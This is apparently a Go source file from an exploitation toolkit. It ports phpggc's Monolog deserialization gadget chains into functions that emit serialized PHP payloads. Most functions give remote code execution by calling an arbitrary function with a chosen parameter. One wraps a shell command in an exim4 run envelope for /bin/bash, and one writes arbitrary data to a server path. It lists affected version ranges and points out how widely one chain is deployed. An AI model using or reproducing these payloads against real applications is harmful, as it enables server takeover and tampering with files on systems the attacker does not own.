package php

import "time"

// This file ports the gadget chains in phpggc/gadgetchains/Monolog/.
// Each function returns bytes byte-identical to phpggc's CLI output for
// the same chain id and parameters. The Go signatures expose the same
// parameter set the upstream chain author published; see README.md for
// the chain catalog with version ranges and gadget vectors.

// monologProcessors builds the "current"+function processors array used
// by Monolog 2.x BufferHandler / GroupHandler chains (RCE/1/2/3/5/6).
func monologProcessors(function string) Node {
	return ArrayOf(
		Entry(Int(0), Str(phpFunc("current"))),
		Entry(Int(1), Str(function)),
	)
}

// monologBufferEntry builds the inner record of a Monolog buffer:
// a:2:{i:0;<parameter>;s:5:"level";<level>;}. Used by every Monolog 2.x
// chain that lands its parameter inside a BufferHandler / FCH record.
// Level varies: Null for the canonical RCE1/2/3/5/6 path, Int(0) for the
// RCE7 self-referencing variant.
func monologBufferEntry(parameter string, level Node) Node {
	return ArrayOf(
		Entry(Int(0), Str(parameter)),
		Entry(Str(phpProp("level")), level),
	)
}

// monolog2xBufferHandlerProps builds the 7-property body of a Monolog 2.x
// BufferHandler (handler, bufferSize, buffer, level, initialized,
// bufferLimit, processors). handlerValue is the nested handler node
// (often a reference back to the wrapping object) and bufferRecord is
// the buffer payload. processorsValue holds the [current, function]
// pair when this BufferHandler is the gadget-execution site.
func monolog2xBufferHandlerProps(handlerValue, bufferRecord, processorsValue Node) []Prop {
	return []Prop{
		Prot(phpProp("handler"), handlerValue),
		Prot(phpProp("bufferSize"), Int(-1)),
		Prot(phpProp("buffer"), bufferRecord),
		Prot(phpProp("level"), Null()),
		Prot(phpProp("initialized"), Bool(true)),
		Prot(phpProp("bufferLimit"), Int(-1)),
		Prot(phpProp("processors"), processorsValue),
	}
}

// MonologRCE1 builds the Monolog 1.4.1-1.6.0 / 1.17.2-2.7.0+ chain by
// cfreal: SyslogUdpHandler -> BufferHandler with a back-reference at
// r:2. Vector: __destruct. Calls function(parameter).
func MonologRCE1(function, parameter string) []byte {
	return monologSyslogUDPRCE(function, parameter, Prot(phpProp("socket"), nil))
}

// MonologRCE2 is RCE1's variant with a public $socket property (not
// protected). Same version range and vector; some forks of Monolog
// dropped the visibility modifier.
func MonologRCE2(function, parameter string) []byte {
	return monologSyslogUDPRCE(function, parameter, Pub(phpProp("socket"), nil))
}

// monologSyslogUDPRCE builds the shape shared by RCE1 / RCE2:
// SyslogUdpHandler whose $socket is a BufferHandler with a back-reference
// at r:2 and processors = [current, function]. socketProp.Name carries
// the visibility (protected for RCE1, public for RCE2); socketProp.Value
// is filled in by this helper with the inner BufferHandler.
func monologSyslogUDPRCE(function, parameter string, socketProp Prop) []byte {
	bufferHandler := Object(phpClass("Monolog.BufferHandler"), monolog2xBufferHandlerProps(
		Ref(2),
		ArrayOf(Entry(Int(0), monologBufferEntry(parameter, Null()))),
		monologProcessors(function),
	)...)
	socketProp.Value = bufferHandler

	return Dump(Object(phpClass("Monolog.SyslogUdpHandler"), socketProp))
}

// MonologRCE3 builds the Monolog 1.1.0-1.10.0 chain by theBumble:
// BufferHandler wrapping NativeMailerHandler. The mailer's processors
// hold [current, function]; the buffer record carries the parameter.
// Vector: __destruct.
func MonologRCE3(function, parameter string) []byte {
	mailer := Object(
		phpClass("Monolog.NativeMailerHandler"),
		Prot(phpProp("to"), Null()),
		Prot(phpProp("subject"), Null()),
		Prot(phpProp("headers"), Null()),
		Prot(phpProp("level"), Null()),
		Prot(phpProp("bubble"), Bool(false)),
		Prot(phpProp("formatter"), Null()),
		Prot(phpProp("processors"), monologProcessors(function)),
	)

	return Dump(Object(
		phpClass("Monolog.BufferHandler"),
		Prot(phpProp("handler"), mailer),
		Prot(phpProp("bufferSize"), Int(-1)),
		Prot(phpProp("buffer"), ArrayOf(Entry(Int(0), monologBufferEntry(parameter, Null())))),
		Prot(phpProp("level"), Null()),
		Prot(phpProp("bubble"), Bool(false)),
		Prot(phpProp("formatter"), Null()),
		Prot(phpProp("processors"), Null()),
	))
}

// MonologRCE4 builds the Monolog Command-injection chain by whira
// targeting Debian's exim4 MTA via mail() with extended-string syntax.
// Affected: ? <= 2.4.4+. Vector: __destruct. The command is wrapped in
// the exim4 `${run{/bin/bash -c "<cmd>"}{yes}{no}}` envelope as the
// chain requires.
func MonologRCE4(command string) []byte {
	exim4Payload := renderTemplate("exim4_command", command)

	mailer := Object(
		phpClass("Monolog.NativeMailerHandler"),
		Prot(phpProp("level"), Int(1)),
		Prot(phpProp("processors"), ArrayOf(Entry(Int(0), Str(phpFunc("array_reverse"))))),
		Prot(phpProp("formatter"), Object(
			phpClass("Monolog.LineFormatter"),
			Prot(phpProp("format"), Str(phpLiteral("empty"))),
		)),
		Prot(phpProp("maxColumnWidth"), Int(20)),
		Prot(phpProp("parameters"), ArrayOf(Entry(Int(0), Str(phpLiteral("-be"))))),
		Prot(phpProp("to"), ArrayOf(Entry(Int(0), Str(phpLiteral("init@localhost"))))),
		Prot(phpProp("headers"), ArrayOf(Entry(Int(0), Str(exim4Payload)))),
	)

	buffer := Object(
		phpClass("Monolog.BufferHandler"),
		Prot(phpProp("bufferSize"), Int(2)),
		Prot(phpProp("handler"), mailer),
		Prot(phpProp("buffer"), ArrayOf(Entry(Int(0), ArrayOf(
			Entry(Str(phpProp("level")), Int(100)),
			Entry(Str(phpProp("message")), Int(1)),
			Entry(Str(phpProp("context")), ArrayOf()),
			Entry(Str(phpProp("extra")), ArrayOf()),
			Entry(Str(phpProp("channel")), Int(1)),
		)))),
	)

	return Dump(Object(
		phpClass("Monolog.RollbarHandler"),
		Priv(phpClass("Monolog.RollbarHandler"), phpProp("hasRecords"), Bool(true)),
		Prot(phpProp("rollbarLogger"), buffer),
	))
}

// MonologRCE5 builds the Monolog 1.25-2.7.0+ chain by mayfly:
// FingersCrossedHandler wrapping GroupHandler whose single processor
// fires function(parameter). Vector: __destruct.
func MonologRCE5(function, parameter string) []byte {
	groupHandler := Object(
		phpClass("Monolog.GroupHandler"),
		Prot(phpProp("processors"), monologProcessors(function)),
	)

	return Dump(Object(
		phpClass("Monolog.FingersCrossedHandler"),
		Prot(phpProp("passthruLevel"), Int(0)),
		Prot(phpProp("buffer"), ArrayOf(Entry(Str(phpProp("test")), monologBufferEntry(parameter, Null())))),
		Prot(phpProp("handler"), groupHandler),
	))
}

// MonologRCE6 builds the Monolog 1.10.0-2.7.0+ chain by mayfly:
// FingersCrossedHandler wrapping BufferHandler. Vector: __destruct.
// Among the most widely deployed Monolog chains, since Monolog 1.10 is
// a transitive dependency of most modern PHP frameworks.
func MonologRCE6(function, parameter string) []byte {
	bufferHandler := Object(phpClass("Monolog.BufferHandler"), monolog2xBufferHandlerProps(
		Null(),
		Null(),
		monologProcessors(function),
	)...)

	return Dump(Object(
		phpClass("Monolog.FingersCrossedHandler"),
		Prot(phpProp("passthruLevel"), Int(0)),
		Prot(phpProp("buffer"), ArrayOf(Entry(Str(phpProp("test")), monologBufferEntry(parameter, Null())))),
		Prot(phpProp("handler"), bufferHandler),
	))
}

// MonologRCE7 builds the Monolog 1.10.0-2.7.0+ chain by mir-hossein:
// self-referencing FingersCrossedHandler that abuses pos() (alias of
// current()) and stores its own "processors" array as an undeclared
// property. Vector: __destruct. The handler property is a back-reference
// to the outer FCH at r:1, avoiding the need for a second object.
func MonologRCE7(function, parameter string) []byte {
	return Dump(Object(
		phpClass("Monolog.FingersCrossedHandler"),
		Prot(phpProp("passthruLevel"), Int(0)),
		Prot(phpProp("handler"), Ref(1)),
		Prot(phpProp("buffer"), ArrayOf(Entry(Int(0), monologBufferEntry(parameter, Int(0))))),
		Prot(phpProp("processors"), ArrayOf(
			Entry(Int(0), Str(phpFunc("pos"))),
			Entry(Int(1), Str(function)),
		)),
	))
}

// MonologRCE8 builds the Monolog 3.0.0-3.1.0+ chain by Charles Fol +
// mir-hossein: GroupHandler -> BufferHandler -> LogRecord using PHP 8.1
// enums (E:...). The BufferHandler's processors run
// get_object_vars(end(...)) which surfaces the LogRecord's mixed
// property, then function(mixed). Vector: __destruct.
func MonologRCE8(function, parameter string) []byte {
	logRecord := Object(
		phpClass("Monolog.LogRecord"),
		Pub(phpProp("level"), Enum(phpClass("Monolog.Level"), phpLiteral("Debug"))),
		Pub(phpProp("mixed"), Str(parameter)),
	)

	bufferHandler := Object(
		phpClass("Monolog.BufferHandler"),
		Prot(phpProp("handler"), Ref(3)),
		Prot(phpProp("bufferSize"), Int(1)),
		Prot(phpProp("bufferLimit"), Int(0)),
		Prot(phpProp("buffer"), ArrayOf(Entry(Int(0), logRecord))),
		Prot(phpProp("initialized"), Bool(true)),
		Prot(phpProp("processors"), ArrayOf(
			Entry(Int(0), Str(phpFunc("get_object_vars"))),
			Entry(Int(1), Str(phpFunc("end"))),
			Entry(Int(2), Str(function)),
		)),
	)

	return Dump(Object(
		phpClass("Monolog.GroupHandler"),
		Prot(phpProp("handlers"), ArrayOf(Entry(Int(0), bufferHandler))),
	))
}

// MonologRCE9 builds the Monolog 3.0.0-3.1.0+ chain by mir-hossein:
// FingersCrossedHandler with passthruLevel as a Level enum and
// a LogRecord whose "level" back-references the enum at r:2. The
// processors run get_object_vars(end(...)), surfacing the LogRecord's
// mixed property and feeding it to function. Vector: __destruct.
func MonologRCE9(function, parameter string) []byte {
	logRecord := Object(
		phpClass("Monolog.LogRecord"),
		Pub(phpProp("level"), Ref(2)),
		Pub(phpProp("mixed"), Str(parameter)),
	)

	return Dump(Object(
		phpClass("Monolog.FingersCrossedHandler"),
		Prot(phpProp("passthruLevel"), Enum(phpClass("Monolog.Level"), phpLiteral("Debug"))),
		Prot(phpProp("handler"), Ref(1)),
		Prot(phpProp("buffer"), ArrayOf(Entry(Int(0), logRecord))),
		Prot(phpProp("processors"), ArrayOf(
			Entry(Int(0), Str(phpFunc("get_object_vars"))),
			Entry(Int(1), Str(phpFunc("end"))),
			Entry(Int(2), Str(function)),
		)),
	))
}

// MonologFW1 builds the Monolog 3.0.0-3.1.0+ FileWrite chain by
// mir-hossein: GroupHandler -> DeduplicationHandler whose
// deduplicationStore is the target path. The deduplicationLevel
// back-reference (r:8) triggers the write. data is the bytes to drop.
// when sets the LogRecord's datetime (use time.Now() in production;
// tests pin a frozen timestamp for byte-equality against testdata).
// Note: CR / LF in data are silently replaced with spaces, matching
// phpggc's preg_replace('/[\r\n]/', ' ', $data) shape.
//
// The DateTimeImmutable wire shape includes a microsecond-precision
// 'date' string and 'timezone' that defaults to UTC (the canonical form
// phpggc emits). when is normalised to UTC.
func MonologFW1(remotePath, data string, when time.Time) []byte {
	cleaned := monologStripCRLF(data)
	dateStr := when.UTC().Format("2006-01-02 15:04:05.000000")

	datetime := Object(
		phpClass("DateTimeImmutable"),
		Pub(phpProp("date"), Str(dateStr)),
		Pub(phpProp("timezone_type"), Int(3)),
		Pub(phpProp("timezone"), Str(phpLiteral("UTC"))),
	)

	logRecord := Object(
		phpClass("Monolog.LogRecord"),
		Pub(phpProp("level"), Enum(phpClass("Monolog.Level"), phpLiteral("Debug"))),
		Pub(phpProp("message"), Str(cleaned)),
		Pub(phpProp("datetime"), datetime),
	)

	deduplication := Object(
		phpClass("Monolog.DeduplicationHandler"),
		Prot(phpProp("deduplicationStore"), Str(remotePath)),
		Prot(phpProp("bufferSize"), Int(1)),
		Prot(phpProp("buffer"), ArrayOf(Entry(Int(0), logRecord))),
		Prot(phpProp("deduplicationLevel"), Ref(8)),
	)

	return Dump(Object(
		phpClass("Monolog.GroupHandler"),
		Prot(phpProp("handlers"), ArrayOf(Entry(Int(0), deduplication))),
	))
}

// monologStripCRLF mirrors phpggc's preg_replace('/[\r\n]/', ' ', $data)
// applied to the FW1 data parameter so CR / LF bytes do not break the
// deduplication store's line-oriented format.
func monologStripCRLF(s string) string {
	b := []byte(s)
	for i, c := range b {
		if c == '\r' || c == '\n' {
			b[i] = ' '
		}
	}

	return string(b)
}
